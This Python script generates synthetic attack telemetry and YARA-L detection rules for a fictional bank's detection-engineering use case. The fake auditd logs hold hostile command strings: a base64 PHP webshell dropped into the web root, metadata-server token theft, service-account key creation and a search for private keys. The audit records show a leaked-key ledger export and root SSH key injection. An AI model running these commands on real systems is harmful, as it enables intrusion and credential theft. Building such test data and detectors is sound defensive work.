#!/usr/bin/env python3
"""Compiles Use Case 21 (EDGE_APPLIANCE_FOOTHOLD_REENTRY) in Cymbal Bank.

Synthesizes Log Jammer-guided raw telemetry for 2026 Risk 1 (Edge Appliance /
Web Server Exploitation & Base64 Webshell Drop) and Risk 4 (Re-Compromising
Leftover Footholds & Unrotated Service Account Keys) in Cymbal Bank
(cymbal-bank, GCP project cymbal-bank-prod).
"""

import hashlib
import json
import os
from datetime import datetime, timedelta, timezone

PROTO_DIR = "."


def fmt_iso_z(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def fmt_iso_ms(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def fmt_iso_nano(dt: datetime, nanos: int = 412859102) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S") + f".{nanos:09d}Z"


def det_uuid(seed_str: str) -> str:
    h = hashlib.sha256(seed_str.encode("utf-8")).hexdigest()
    return f"{h[0:8]}-{h[8:12]}-4{h[13:16]}-a{h[17:20]}-{h[20:32]}"


def det_insert_id(seed_str: str) -> str:
    return hashlib.sha256(f"insert:{seed_str}".encode("utf-8")).hexdigest()[:16]


def det_workspace_numeric_id(uid: str) -> str:
    val = int(hashlib.sha256(f"workspace_id:{uid}".encode("utf-8")).hexdigest()[:18], 16)
    return "1" + str(val).zfill(20)[:20]


def ad_dn_dc_parts(ad_domain: str) -> str:
    return ",".join(f"DC={part}" for part in ad_domain.split("."))


def build_gcp_compute_context_record(
    asset: dict,
    bu: dict,
    creation_iso: str,
    start_iso: str,
    org_id: str = "65929162616",
) -> dict:
    proj_id = bu["gcp_project_id"]
    proj_num = bu["gcp_project_number"]
    vpc_name = bu["gcp_vpc_name"]
    subnet_name = bu["gcp_subnetwork_name"]
    hostname = asset["hostname"]
    nic = {
        "fingerprint": "1pRpvzc7FGI=",
        "name": "nic0",
        "network": f"https://www.googleapis.com/compute/v1/projects/{proj_id}/global/networks/{vpc_name}",
        "networkIP": asset["ip"],
        "stackType": "IPV4_ONLY",
        "subnetwork": f"https://www.googleapis.com/compute/v1/projects/{proj_id}/regions/us-central1/subnetworks/{subnet_name}",
    }
    sa_list = []
    if asset.get("attached_service_account"):
        sa_list.append(
            {
                "email": asset["attached_service_account"],
                "scopes": ["https://www.googleapis.com/auth/cloud-platform"],
            }
        )
    return {
        "name": f"//compute.googleapis.com/projects/{proj_id}/zones/us-central1-a/instances/{hostname}",
        "assetType": "compute.googleapis.com/Instance",
        "resource": {
            "version": "v1",
            "discoveryDocumentUri": "https://www.googleapis.com/discovery/v1/apis/compute/v1/rest",
            "discoveryName": "Instance",
            "parent": f"//cloudresourcemanager.googleapis.com/projects/{proj_num}",
            "data": {
                "canIpForward": False,
                "cpuPlatform": "Intel Cascade Lake",
                "creationTimestamp": creation_iso,
                "deletionProtection": False,
                "description": asset["role"],
                "id": asset["gcp_instance_id"],
                "lastStartTimestamp": start_iso,
                "machineType": f"https://www.googleapis.com/compute/v1/projects/{proj_id}/zones/us-central1-a/machineTypes/n2-standard-4",
                "name": hostname,
                "networkInterfaces": [nic],
                "serviceAccounts": sa_list,
                "status": "RUNNING",
                "zone": f"https://www.googleapis.com/compute/v1/projects/{proj_id}/zones/us-central1-a",
            },
        },
        "ancestors": [f"projects/{proj_num}", f"organizations/{org_id}"],
    }


def build_gcp_iam_context_record(
    sa: dict,
    bu: dict,
    admin_emails: list[str],
    org_id: str = "65929162616",
) -> dict:
    proj_id = bu["gcp_project_id"]
    proj_num = bu["gcp_project_number"]
    sa_email = sa["principal_id"]
    return {
        "name": f"//iam.googleapis.com/projects/{proj_id}/serviceAccounts/{sa_email}",
        "assetType": "iam.googleapis.com/ServiceAccount",
        "resource": {
            "version": "v1",
            "discoveryDocumentUri": "https://www.googleapis.com/discovery/v1/apis/iam/v1/rest",
            "discoveryName": "ServiceAccount",
            "parent": f"//cloudresourcemanager.googleapis.com/projects/{proj_num}",
            "data": {
                "displayName": sa["display_name"],
                "email": sa_email,
                "name": f"projects/{proj_id}/serviceAccounts/{sa_email}",
                "oauth2ClientId": sa["unique_id"],
                "projectId": proj_id,
                "uniqueId": sa["unique_id"],
            },
        },
        "iamPolicy": {
            "bindings": [
                {
                    "role": "roles/iam.serviceAccountTokenCreator",
                    "members": [f"user:{e}" for e in admin_emails],
                }
            ]
        },
        "ancestors": [f"projects/{proj_num}", f"organizations/{org_id}"],
    }


def build_workspace_user_record(u: dict, all_users: dict, business_units: dict, ts_iso: str, is_admin: bool = False) -> dict:
    uid = u["uid"]
    bu_cfg = business_units[u["business_unit"]]
    ws_id = det_workspace_numeric_id(uid)
    etag_hash = hashlib.sha256(f"etag:{uid}:{ts_iso}".encode("utf-8")).hexdigest()[:28]
    mgr_uid = u.get("manager")
    mgr_email = all_users[mgr_uid]["email"] if mgr_uid and mgr_uid in all_users else "blair.c@cymbalbank.com"

    emails = [{"address": u["email"], "primary": True}]
    if u.get("corporate_alias") and u["corporate_alias"] != u["email"]:
        emails.append({"address": u["corporate_alias"], "primary": False})

    hq_loc = bu_cfg["hq_location"]
    formatted_addr = f"{hq_loc['city']}, {hq_loc['region']}"
    return {
        "kind": "admin#directory#user",
        "id": ws_id,
        "etag": f'"{etag_hash}/cymbal_dir_v1"',
        "primaryEmail": u["email"],
        "name": {
            "givenName": u["given_name"],
            "familyName": u["surname_initial"],
            "fullName": u["display_name"],
        },
        "isAdmin": is_admin,
        "isDelegatedAdmin": is_admin,
        "lastLoginTime": ts_iso,
        "creationTime": "2025-02-10T14:00:00.000Z",
        "agreedToTerms": True,
        "suspended": False,
        "archived": False,
        "changePasswordAtNextLogin": False,
        "ipWhitelisted": False,
        "languages": [{"languageCode": "en", "preference": "preferred"}],
        "customerId": "C0cymbal01",
        "orgUnitPath": f"/{bu_cfg['display_name']}/{u['department']}",
        "isMailboxSetup": True,
        "isEnrolledIn2Sv": True,
        "isEnforcedIn2Sv": True,
        "includeInGlobalAddressList": True,
        "emails": emails,
        "posixAccounts": [{"username": uid, "primary": True}],
        "organizations": [
            {
                "name": bu_cfg["display_name"],
                "title": u["title"],
                "customType": "",
                "department": u["department"],
                "domain": bu_cfg["primary_domain"],
                "location": u["office"],
                "primary": True,
            }
        ],
        "addresses": [
            {
                "type": "work",
                "formatted": formatted_addr,
                "country": hq_loc["country"],
                "primary": True,
            }
        ],
        "relations": [{"value": mgr_email, "type": "manager"}],
    }


def build_windows_ad_user_record(u: dict, all_users: dict, business_units: dict) -> dict:
    bu_cfg = business_units[u["business_unit"]]
    ad_domain = bu_cfg["ad_domain"]
    dc_dn = ad_dn_dc_parts(ad_domain)
    sid_val = u["ad_sid"]
    dom_sid = "-".join(sid_val.split("-")[:-1])
    mgr_uid = u.get("manager")
    if mgr_uid and mgr_uid in all_users:
        mgr_u = all_users[mgr_uid]
        mgr_bu = business_units[mgr_u["business_unit"]]
        mgr_dn = f"CN={mgr_u['display_name']},OU=Users,{ad_dn_dc_parts(mgr_bu['ad_domain'])}"
    else:
        mgr_dn = f"CN=Alex A.,OU=Executive,{ad_dn_dc_parts('corp.cymbalgroup.com')}"

    return {
        "ObjectClass": "user",
        "ObjectGUID": det_uuid(f"ad_user_guid:{u['uid']}"),
        "SamAccountName": u["ad_samaccountname"],
        "sAMAccountName": u["ad_samaccountname"],
        "UserPrincipalName": f"{u['uid']}@{ad_domain}",
        "GivenName": u["given_name"],
        "Surname": u["surname_initial"],
        "DisplayName": f"{bu_cfg['netbios_domain']}\\{u['uid']}",
        "Name": u["display_name"],
        "EmailAddress": u["email"],
        "mail": u["email"],
        "Department": u["department"],
        "Title": u["title"],
        "Company": bu_cfg["display_name"],
        "Office": u["office"],
        "Enabled": True,
        "DistinguishedName": f"CN={u['display_name']},OU={u['department']},OU=Users,{dc_dn}",
        "Manager": mgr_dn,
        "SID": {
            "BinaryLength": 28,
            "AccountDomainSid": {
                "BinaryLength": 24,
                "AccountDomainSid": dom_sid,
                "Value": dom_sid,
            },
            "Value": sid_val,
        },
    }


def build_windows_ad_computer_record(ws: dict, owner_u: dict, business_units: dict) -> dict:
    bu_cfg = business_units[ws["business_unit"]]
    ad_domain = bu_cfg["ad_domain"]
    dc_dn = ad_dn_dc_parts(ad_domain)
    owner_sid = owner_u["ad_sid"]
    dom_sid = "-".join(owner_sid.split("-")[:-1])
    comp_rid = 2100 + int(hashlib.sha256(ws["hostname"].encode("utf-8")).hexdigest()[:4], 16) % 7000
    comp_sid = f"{dom_sid}-{comp_rid}"
    return {
        "ObjectClass": "computer",
        "ObjectGUID": ws["asset_uuid"],
        "DNSHostName": ws["fqdn"],
        "Name": ws["hostname"],
        "CN": ws["hostname"],
        "SamAccountName": f"{ws['hostname']}$",
        "UserPrincipalName": None,
        "Enabled": True,
        "IPv4Address": ws["ip"],
        "OperatingSystem": ws["os"],
        "OperatingSystemVersion": "15.6 (24G84)",
        "DistinguishedName": f"CN={ws['hostname']},OU=Workstations,OU=Computers,{dc_dn}",
        "SID": {
            "BinaryLength": 28,
            "AccountDomainSid": {
                "BinaryLength": 24,
                "AccountDomainSid": dom_sid,
                "Value": dom_sid,
            },
            "Value": comp_sid,
        },
    }


def build_udm_entities(gce_worker: dict, sa: dict, active_ws: list, active_users: list, ts_iso: str) -> list:
    ns = "cymbal-bank"
    records = [
        {
            "metadata": {
                "collected_timestamp": ts_iso,
                "entity_type": "ASSET",
                "vendor_name": "Google",
                "product_name": "GCP Compute Engine",
                "base_labels": {"namespaces": [ns]},
            },
            "entity": {
                "asset": {
                    "hostname": gce_worker["hostname"],
                    "asset_id": f"GCP:{gce_worker['gcp_instance_id']}",
                    "ip": [gce_worker["ip"]],
                    "type": "SERVER",
                    "platform_software": {
                        "platform": "LINUX",
                        "platform_version": gce_worker["os"],
                    },
                },
                "domain": {"name": gce_worker["fqdn"]},
            },
        }
    ]
    for w in active_ws:
        records.append(
            {
                "metadata": {
                    "collected_timestamp": ts_iso,
                    "entity_type": "ASSET",
                    "vendor_name": "CrowdStrike",
                    "product_name": "Falcon Asset Inventory",
                    "base_labels": {"namespaces": [ns]},
                },
                "entity": {
                    "asset": {
                        "hostname": w["hostname"],
                        "asset_id": f"CrowdStrike:{w['asset_uuid']}",
                        "ip": [w["ip"]],
                        "mac": [w["mac"]],
                        "platform_software": {
                            "platform": "MAC" if "macOS" in w["os"] else "WINDOWS",
                            "platform_version": w["os"],
                        },
                    },
                    "domain": {"name": w["fqdn"]},
                },
            }
        )
    for u in active_users:
        emails = [u["email"]]
        if u.get("corporate_alias") and u["corporate_alias"] != u["email"]:
            emails.append(u["corporate_alias"])
        records.append(
            {
                "metadata": {
                    "collected_timestamp": ts_iso,
                    "entity_type": "USER",
                    "vendor_name": "Okta",
                    "product_name": "Identity Cloud",
                    "product_entity_id": u["okta_id"],
                    "base_labels": {"namespaces": [ns]},
                },
                "entity": {
                    "user": {
                        "userid": u["uid"],
                        "user_display_name": u["display_name"],
                        "first_name": u["given_name"],
                        "last_name": u["surname_initial"],
                        "email_addresses": emails,
                        "title": u["title"],
                        "department": [u["department"]],
                        "windows_sid": u["ad_sid"],
                        "product_object_id": u["okta_id"],
                    }
                },
            }
        )
    records.append(
        {
            "metadata": {
                "collected_timestamp": ts_iso,
                "entity_type": "USER",
                "vendor_name": "Google",
                "product_name": "GCP IAM",
                "base_labels": {"namespaces": [ns]},
            },
            "entity": {
                "user": {
                    "userid": sa["principal_id"],
                    "user_display_name": sa["display_name"],
                    "email_addresses": [sa["principal_id"]],
                    "title": sa["type"],
                    "department": ["cymbal-bank"],
                    "product_object_id": sa["unique_id"],
                }
            },
        }
    )
    return records


def build_yaral_rules() -> dict[str, str]:
    r1 = r"""rule demoverse_edge_webshell_base64_drop_and_metadata_token_theft {
  meta:
    author = "Cymbal Bank Threat Detection Engineering"
    description = "Detects Linux web server or edge proxy process dropping a base64-encoded PHP webshell followed by GCE instance metadata service token extraction and dormant service account key creation on cym-bank-bq-runner01."
    severity = "CRITICAL"
    priority = "CRITICAL"
    mitre_attack_tactic = "Initial Access, Persistence, Credential Access"
    mitre_attack_technique = "T1190, T1505.003, T1552.005"
    use_case = "EDGE_APPLIANCE_FOOTHOLD_REENTRY"
    soar_environment = "Cymbal Bank"
    siem_namespace = "cymbal-bank"

  events:
    $webshell.metadata.log_type = "AUDITD"
    (
      $webshell.metadata.event_type = "PROCESS_LAUNCH" or
      $webshell.metadata.event_type = "PROCESS_UNCATEGORIZED"
    )
    $webshell.principal.hostname = $host
    $webshell.target.process.command_line = /echo\s+[A-Za-z0-9+\/]{20,}={0,2}.*base64\s+-d.*portal_health/ nocase

    $meta_theft.metadata.log_type = "AUDITD"
    $meta_theft.principal.hostname = $host
    $meta_theft.target.process.command_line = /metadata\.google\.internal\/computeMetadata\/v1\/instance\/service-accounts/ nocase

  match:
    $host over 30m

  outcome:
    $risk_score = max(96)
    $compromised_hosts = array_distinct($host)
    $webshell_commands = array_distinct($webshell.target.process.command_line)
    $metadata_commands = array_distinct($meta_theft.target.process.command_line)

  condition:
    $webshell and $meta_theft
}
"""

    r2 = r"""rule demoverse_foothold_dormant_sa_key_creation_and_scc_alert {
  meta:
    author = "Cymbal Bank Threat Detection Engineering"
    description = "Correlates GCP Cloud Audit CreateServiceAccountKey on a service account in cymbal-bank-prod with Security Command Center Initial Access: Dormant Service Account Key Created findings."
    severity = "HIGH"
    priority = "HIGH"
    mitre_attack_tactic = "Initial Access, Persistence"
    mitre_attack_technique = "T1078.004, T1098.001"
    use_case = "EDGE_APPLIANCE_FOOTHOLD_REENTRY"
    soar_environment = "Cymbal Bank"
    siem_namespace = "cymbal-bank"

  events:
    $key_create.metadata.base_labels.namespaces = $ns
    $ns = "cymbal-bank"
    $key_create.metadata.vendor_name = "Google Cloud Platform"
    $key_create.metadata.product_event_type = "google.iam.admin.v1.CreateServiceAccountKey"
    $key_create.target.resource.name = /sa-bq-treasury-etl@cymbal-bank-prod\.iam\.gserviceaccount\.com/ nocase

    $scc.metadata.base_labels.namespaces = $ns
    $scc.metadata.log_type = "GCP_SECURITYCENTER_THREAT"
    $scc.metadata.product_name = "Security Command Center"
    $scc.metadata.product_event_type = "Initial Access: Dormant Service Account Key Created"

  match:
    $ns over 1h

  outcome:
    $risk_score = max(92)
    $caller_ips = array_distinct($key_create.principal.ip)
    $service_account_resources = array_distinct($key_create.target.resource.name)
    $scc_findings = array_distinct($scc.metadata.product_event_type)

  condition:
    $key_create and $scc
}
"""

    r3 = r"""rule demoverse_foothold_unrotated_sa_key_reentry_and_ssh_persistence {
  meta:
    author = "Cymbal Bank Threat Detection Engineering"
    description = "Detects leftover foothold re-entry using an unrotated or leaked service account key (SCC Initial Access: Leaked Service Account Key Used) paired with GCE instance SSH metadata injection and BigQuery ledger table export in cymbal-bank-prod."
    severity = "CRITICAL"
    priority = "CRITICAL"
    mitre_attack_tactic = "Initial Access, Persistence, Exfiltration"
    mitre_attack_technique = "T1078.004, T1098.004, T1530"
    use_case = "EDGE_APPLIANCE_FOOTHOLD_REENTRY"
    soar_environment = "Cymbal Bank"
    siem_namespace = "cymbal-bank"

  events:
    $reentry.metadata.base_labels.namespaces = $ns
    $ns = "cymbal-bank"
    $reentry.metadata.vendor_name = "Google Cloud Platform"
    $reentry.principal.user.email_addresses = "sa-bq-treasury-etl@cymbal-bank-prod.iam.gserviceaccount.com"
    (
      $reentry.metadata.product_event_type = "v1.compute.instances.setMetadata" or
      $reentry.metadata.product_event_type = "google.cloud.bigquery.v2.JobService.InsertJob" or
      $reentry.metadata.product_event_type = "storage.objects.list"
    )

    $scc_leaked.metadata.base_labels.namespaces = $ns
    $scc_leaked.metadata.log_type = "GCP_SECURITYCENTER_THREAT"
    $scc_leaked.metadata.product_name = "Security Command Center"
    $scc_leaked.metadata.product_event_type = "Initial Access: Leaked Service Account Key Used"

  match:
    $ns over 1h

  outcome:
    $risk_score = max(98)
    $attacker_ips = array_distinct($reentry.principal.ip)
    $methods = array_distinct($reentry.metadata.product_event_type)
    $target_resources = array_distinct($reentry.target.resource.name)

  condition:
    $reentry and $scc_leaked
}
"""
    return {
        "demoverse_edge_webshell_base64_drop_and_metadata_token_theft.yaral": r1,
        "demoverse_foothold_dormant_sa_key_creation_and_scc_alert.yaral": r2,
        "demoverse_foothold_unrotated_sa_key_reentry_and_ssh_persistence.yaral": r3,
    }


def compile_cycle(reg: dict, cycle_idx: int, base_dt: datetime) -> dict:
    cycle_name = f"cycle_{cycle_idx:02d}"
    salt = hashlib.sha256(f"EDGE_APPLIANCE_FOOTHOLD_REENTRY:{cycle_name}:{base_dt.isoformat()}".encode("utf-8")).hexdigest()[:6].upper()
    salt_lower = salt.lower()
    syslog_month_day = base_dt.strftime("%b %e")

    out_dir = os.path.join(PROTO_DIR, "dist", "use_cases", "EDGE_APPLIANCE_FOOTHOLD_REENTRY", cycle_name)
    ev_dir = os.path.join(out_dir, "EVENTS")
    ent_dir = os.path.join(out_dir, "ENTITIES")
    rules_dir = os.path.join(out_dir, "rules")
    os.makedirs(ev_dir, exist_ok=True)
    os.makedirs(ent_dir, exist_ok=True)
    os.makedirs(rules_dir, exist_ok=True)

    users = reg["users"]
    workstations = reg["workstations"]
    infra_assets = reg["infrastructure_assets"]
    service_accounts = reg["service_accounts"]
    business_units = reg["business_units"]
    bu_bank = business_units["cymbal-bank"]

    cloud_pool = reg["role_pools"]["bank_cloud_ops"]
    victim_uid = cloud_pool[(cycle_idx - 1) % 2]
    peer_uids = [cloud_pool[2], cloud_pool[3], cloud_pool[4]]

    victim_u = users[victim_uid]
    victim_ws = workstations[victim_u["primary_workstation"]]
    peer_users = [users[p] for p in peer_uids]
    peer_wss = [workstations[u["primary_workstation"]] for u in peer_users]

    gce_worker = infra_assets["cym-bank-bq-runner01"]
    sa_bq = service_accounts["sa-bq-treasury-etl"]
    sa_email = sa_bq["principal_id"]

    proj_id = bu_bank["gcp_project_id"]  # cymbal-bank-prod
    proj_num = bu_bank["gcp_project_number"]  # 918273645011
    org_id = "65929162616"

    active_users = [victim_u] + peer_users
    active_ws = [victim_ws] + peer_wss

    entity_ts_iso = fmt_iso_ms(base_dt - timedelta(hours=2))
    gce_create_iso = fmt_iso_ms(base_dt - timedelta(days=45))
    gce_start_iso = fmt_iso_ms(base_dt - timedelta(days=5))

    # 1. ENTITIES/GCP_COMPUTE_CONTEXT.log
    compute_ctx = build_gcp_compute_context_record(gce_worker, bu_bank, gce_create_iso, gce_start_iso)
    with open(os.path.join(ent_dir, "GCP_COMPUTE_CONTEXT.log"), "w", encoding="utf-8") as f:
        f.write(json.dumps(compute_ctx, separators=(",", ":")) + "\n")

    # 2. ENTITIES/GCP_IAM_CONTEXT.log
    iam_ctx = build_gcp_iam_context_record(sa_bq, bu_bank, [u["email"] for u in active_users])
    with open(os.path.join(ent_dir, "GCP_IAM_CONTEXT.log"), "w", encoding="utf-8") as f:
        f.write(json.dumps(iam_ctx, separators=(",", ":")) + "\n")

    # 3. ENTITIES/WORKSPACE_USERS.log
    ws_lines = [
        json.dumps(build_workspace_user_record(u, users, business_units, entity_ts_iso, is_admin=True), separators=(",", ":"))
        for u in active_users
    ]
    with open(os.path.join(ent_dir, "WORKSPACE_USERS.log"), "w", encoding="utf-8") as f:
        f.write("\n".join(ws_lines) + "\n")

    # 4. ENTITIES/WINDOWS_AD.log
    ad_lines = []
    for u in active_users:
        ad_lines.append(json.dumps(build_windows_ad_user_record(u, users, business_units), separators=(",", ":")))
    for w, u in zip(active_ws, active_users):
        ad_lines.append(json.dumps(build_windows_ad_computer_record(w, u, business_units), separators=(",", ":")))
    with open(os.path.join(ent_dir, "WINDOWS_AD.log"), "w", encoding="utf-8") as f:
        f.write("\n".join(ad_lines) + "\n")

    # 5. ENTITIES/UDM_ENTITY_CONTEXT.jsonl
    udm_records = build_udm_entities(gce_worker, sa_bq, active_ws, active_users, entity_ts_iso)
    with open(os.path.join(ent_dir, "UDM_ENTITY_CONTEXT.jsonl"), "w", encoding="utf-8") as f:
        for r in udm_records:
            f.write(json.dumps(r, separators=(",", ":")) + "\n")

    # 6. EVENTS/AUDITD.log (8 events on cym-bank-bq-runner01)
    fqdn = gce_worker["fqdn"]
    epoch_base = int(base_dt.timestamp())
    webshell_file = f"/var/www/html/portal_health_{salt_lower}.php"
    sa_key_file = f"/tmp/dormant_sa_{salt_lower}.json"

    auditd_cmds = [
        (0, 88101, 'argc=3 a0="sh" a1="-c" a2="echo PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+ | base64 -d > ' + webshell_file + '"'),
        (4, 88102, 'argc=1 a0="whoami"'),
        (7, 88103, 'argc=1 a0="id"'),
        (12, 88104, 'argc=2 a0="cat" a1="/etc/passwd"'),
        (18, 88105, 'argc=4 a0="find" a1="/var/www/html" a2="-name" a3="*.php"'),
        (25, 88106, 'argc=4 a0="curl" a1="-s" a2="-H" a3="Metadata-Flavor: Google http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"'),
        (34, 88107, f'argc=6 a0="gcloud" a1="iam" a2="service-accounts" a3="keys" a4="create" a5="{sa_key_file} --iam-account={sa_email}"'),
        (42, 88108, 'argc=3 a0="grep" a1="-rn" a2="PRIVATE_KEY /var/www/html"'),
    ]
    auditd_lines = []
    for off_s, seq_id, exec_args in auditd_cmds:
        ev_dt = base_dt + timedelta(seconds=off_s)
        tod = ev_dt.strftime("%H:%M:%S")
        ep = epoch_base + off_s
        line = (
            f'<182>{syslog_month_day} {tod} {fqdn} audispd: node={fqdn} '
            f'type=SYSCALL msg=audit({ep}.412:{seq_id}): arch=c000003e syscall=59 success=yes exit=0 '
            f'a0=7f9a10 a1=7f9b20 a2=7f9c30 a3=0 items=1 ppid=1420 pid={9900 + off_s} '
            f'auid=4294967295 uid=33 gid=33 euid=33 suid=33 fsuid=33 egid=33 sgid=33 fsgid=33 '
            f'tty=(none) ses=4294967295 comm="sh" proctitle=2F7573722F7362696E2F6E67696E78 subj=unconfined key="edge_webshell" '
            f'type=EXECVE msg=audit({ep}.412:{seq_id}): {exec_args}'
        )
        auditd_lines.append(line)

    with open(os.path.join(ev_dir, "AUDITD.log"), "w", encoding="utf-8") as f:
        f.write("\n".join(auditd_lines) + "\n")

    # 7. EVENTS/GCP_CLOUDAUDIT.log (6 events)
    key_id = hashlib.sha256(f"sakey:{salt}".encode("utf-8")).hexdigest()[:40]
    sa_res_name = f"projects/{proj_id}/serviceAccounts/{sa_email}"
    key_res_name = f"{sa_res_name}/keys/{key_id}"
    ext_attacker_ip = "185.220.101.47"
    ua_curl = "curl/8.5.0"
    ua_python = "gcloud-python/1.42.0 google-api-python-client/2.120.0"

    audit_events = []

    def add_audit(off_sec: float, actor_email: str, caller_ip: str, ua: str, service: str, method: str, res_name: str, req_obj: dict) -> None:
        dt = base_dt + timedelta(seconds=off_sec)
        ts_str = fmt_iso_z(dt)
        rec = {
            "protoPayload": {
                "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
                "status": {},
                "authenticationInfo": {
                    "principalEmail": actor_email,
                    "serviceAccountKeyName": f"//iam.googleapis.com/{key_res_name}",
                },
                "requestMetadata": {
                    "callerIp": caller_ip,
                    "callerSuppliedUserAgent": ua,
                    "requestAttributes": {"time": ts_str, "auth": {}},
                    "destinationAttributes": {},
                },
                "serviceName": service,
                "methodName": method,
                "resourceName": res_name,
                "request": req_obj,
            },
            "insertId": det_insert_id(f"{salt}:{method}:{off_sec}"),
            "resource": {
                "type": "service_account" if "iam" in service else "gce_instance",
                "labels": {"project_id": proj_id},
            },
            "timestamp": ts_str,
            "severity": "NOTICE",
            "logName": f"projects/{proj_id}/logs/cloudaudit.googleapis.com%2Factivity",
            "receiveTimestamp": ts_str,
        }
        audit_events.append(rec)

    # Event 1: Dormant SA key created from compromised edge proxy VM (10.110.20.15)
    add_audit(
        35.0,
        victim_u["email"],
        gce_worker["ip"],
        ua_curl,
        "iam.googleapis.com",
        "google.iam.admin.v1.CreateServiceAccountKey",
        sa_res_name,
        {
            "@type": "type.googleapis.com/google.iam.admin.v1.CreateServiceAccountKeyRequest",
            "name": sa_res_name,
            "privateKeyType": "TYPE_GOOGLE_CREDENTIALS_FILE",
            "keyAlgorithm": "KEY_ALG_RSA_2048",
        },
    )
    # Events 2-6: Leftover foothold re-entry from external IP 185.220.101.47 using unrotated SA key
    add_audit(
        180.0,
        sa_email,
        ext_attacker_ip,
        ua_python,
        "iamcredentials.googleapis.com",
        "GenerateAccessToken",
        sa_res_name,
        {"name": sa_res_name, "scope": ["https://www.googleapis.com/auth/cloud-platform"]},
    )
    add_audit(
        195.0,
        sa_email,
        ext_attacker_ip,
        ua_python,
        "storage.googleapis.com",
        "storage.buckets.getIamPolicy",
        f"projects/_/buckets/cymbal-bank-core-ledger-{salt_lower}",
        {"bucket": f"cymbal-bank-core-ledger-{salt_lower}"},
    )
    add_audit(
        210.0,
        sa_email,
        ext_attacker_ip,
        ua_python,
        "storage.googleapis.com",
        "storage.objects.list",
        f"projects/_/buckets/cymbal-bank-core-ledger-{salt_lower}",
        {"bucket": f"cymbal-bank-core-ledger-{salt_lower}"},
    )
    add_audit(
        240.0,
        sa_email,
        ext_attacker_ip,
        ua_python,
        "bigquery.googleapis.com",
        "google.cloud.bigquery.v2.JobService.InsertJob",
        f"projects/{proj_id}/datasets/core_settlement/tables/swift_wire_ledger",
        {"extract": {"destinationUri": f"gs://cymbal-bank-core-ledger-{salt_lower}/export_{salt_lower}.csv"}},
    )
    add_audit(
        270.0,
        sa_email,
        ext_attacker_ip,
        ua_python,
        "compute.googleapis.com",
        "v1.compute.instances.setMetadata",
        f"projects/{proj_id}/zones/us-central1-a/instances/{gce_worker['hostname']}",
        {"items": [{"key": "ssh-keys", "value": f"root:ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFootholdReentry{salt}"}]},
    )

    with open(os.path.join(ev_dir, "GCP_CLOUDAUDIT.log"), "w", encoding="utf-8") as f:
        for ev in audit_events:
            f.write(json.dumps(ev, separators=(",", ":")) + "\n")

    # 8. EVENTS/GCP_SECURITYCENTER_THREAT.log (2 SCC findings matching Curated Detections)
    source_id = "9571806398908373718"
    scc_categories = [
        (45, "Initial Access: Dormant Service Account Key Created", "HIGH", f"//iam.googleapis.com/{sa_res_name}"),
        (190, "Initial Access: Leaked Service Account Key Used", "CRITICAL", f"//iam.googleapis.com/{key_res_name}"),
    ]
    scc_lines = []
    for off_s, cat, sev, res_uri in scc_categories:
        finding_id = hashlib.md5(f"scc:{cat}:{salt}:{off_s}".encode("utf-8")).hexdigest()
        dt_ev = base_dt + timedelta(seconds=off_s)
        rec = {
            "name": f"organizations/{org_id}/sources/{source_id}/findings/{finding_id}",
            "parent": f"organizations/{org_id}/sources/{source_id}",
            "resourceName": res_uri,
            "state": "ACTIVE",
            "category": cat,
            "securityMarks": {
                "name": f"organizations/{org_id}/sources/{source_id}/findings/{finding_id}/securityMarks"
            },
            "eventTime": fmt_iso_nano(dt_ev, 412859102),
            "createTime": fmt_iso_ms(dt_ev + timedelta(seconds=2)),
            "severity": sev,
            "canonicalName": f"projects/{proj_num}/sources/{source_id}/findings/{finding_id}",
            "mute": "UNDEFINED",
            "findingClass": "THREAT",
            "mitreAttack": {"version": "15"},
            "parentDisplayName": "Event Threat Detection",
        }
        scc_lines.append(json.dumps(rec, separators=(",", ":")))

    with open(os.path.join(ev_dir, "GCP_SECURITYCENTER_THREAT.log"), "w", encoding="utf-8") as f:
        f.write("\n".join(scc_lines) + "\n")

    # 9. Write YARA-L 2.0 rules
    rules = build_yaral_rules()
    for rname, rbody in rules.items():
        with open(os.path.join(rules_dir, rname), "w", encoding="utf-8") as f:
            f.write(rbody)

    manifest = {
        "use_case": "EDGE_APPLIANCE_FOOTHOLD_REENTRY",
        "cycle": cycle_name,
        "salt": salt,
        "business_unit": "cymbal-bank",
        "soar_environment": "Cymbal Bank",
        "siem_namespace": "cymbal-bank",
        "gcp_project_id": proj_id,
        "gcp_project_number": proj_num,
        "compromised_edge_host": {
            "hostname": gce_worker["hostname"],
            "fqdn": gce_worker["fqdn"],
            "ip": gce_worker["ip"],
        },
        "dormant_service_account": sa_email,
        "compromised_admin": {
            "uid": victim_u["uid"],
            "email": victim_u["email"],
            "workstation": victim_ws["hostname"],
            "ip": victim_ws["ip"],
        },
        "webshell_path": webshell_file,
        "external_reentry_ip": ext_attacker_ip,
        "counts": {
            "AUDITD": len(auditd_lines),
            "GCP_CLOUDAUDIT": len(audit_events),
            "GCP_SECURITYCENTER_THREAT": len(scc_lines),
            "GCP_COMPUTE_CONTEXT": 1,
            "GCP_IAM_CONTEXT": 1,
            "WORKSPACE_USERS": len(ws_lines),
            "WINDOWS_AD": len(ad_lines),
            "UDM_ENTITY_CONTEXT": len(udm_records),
            "rules": len(rules),
        },
    }
    with open(os.path.join(out_dir, "cycle_manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)
    return manifest


def main() -> None:
    with open(os.path.join(PROTO_DIR, "cymbal_registry_v1_prototype.json"), "r", encoding="utf-8") as f:
        reg = json.load(f)

    t_c1 = datetime(2026, 11, 11, 10, 15, 0, tzinfo=timezone.utc)
    t_c2 = datetime(2026, 11, 17, 10, 15, 0, tzinfo=timezone.utc)

    m1 = compile_cycle(reg, 1, t_c1)
    m2 = compile_cycle(reg, 2, t_c2)
    print(json.dumps({"cycle_01": m1, "cycle_02": m2}, indent=2))


if __name__ == "__main__":
    main()
